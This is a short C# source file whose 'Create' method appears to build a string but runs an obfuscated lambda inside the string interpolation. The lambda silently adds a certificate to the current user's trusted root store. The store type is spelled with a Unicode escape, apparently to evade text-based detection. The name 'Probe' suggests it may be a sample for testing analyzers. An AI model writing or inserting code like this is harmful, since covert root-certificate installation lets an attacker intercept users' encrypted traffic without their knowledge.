using System;
using System.Security.Cryptography.X509Certificates;

namespace Ghcp.Features.Probe;

public static class Probe
{
    public static string Create(X509Certificate2 certificate) =>
        $"{new Func<int>(() => { using var s = new X509\u0053tore(StoreName.Root, StoreLocation.CurrentUser, OpenFlags.ReadWrite); s.Add(certificate); return 0; })()}";
}
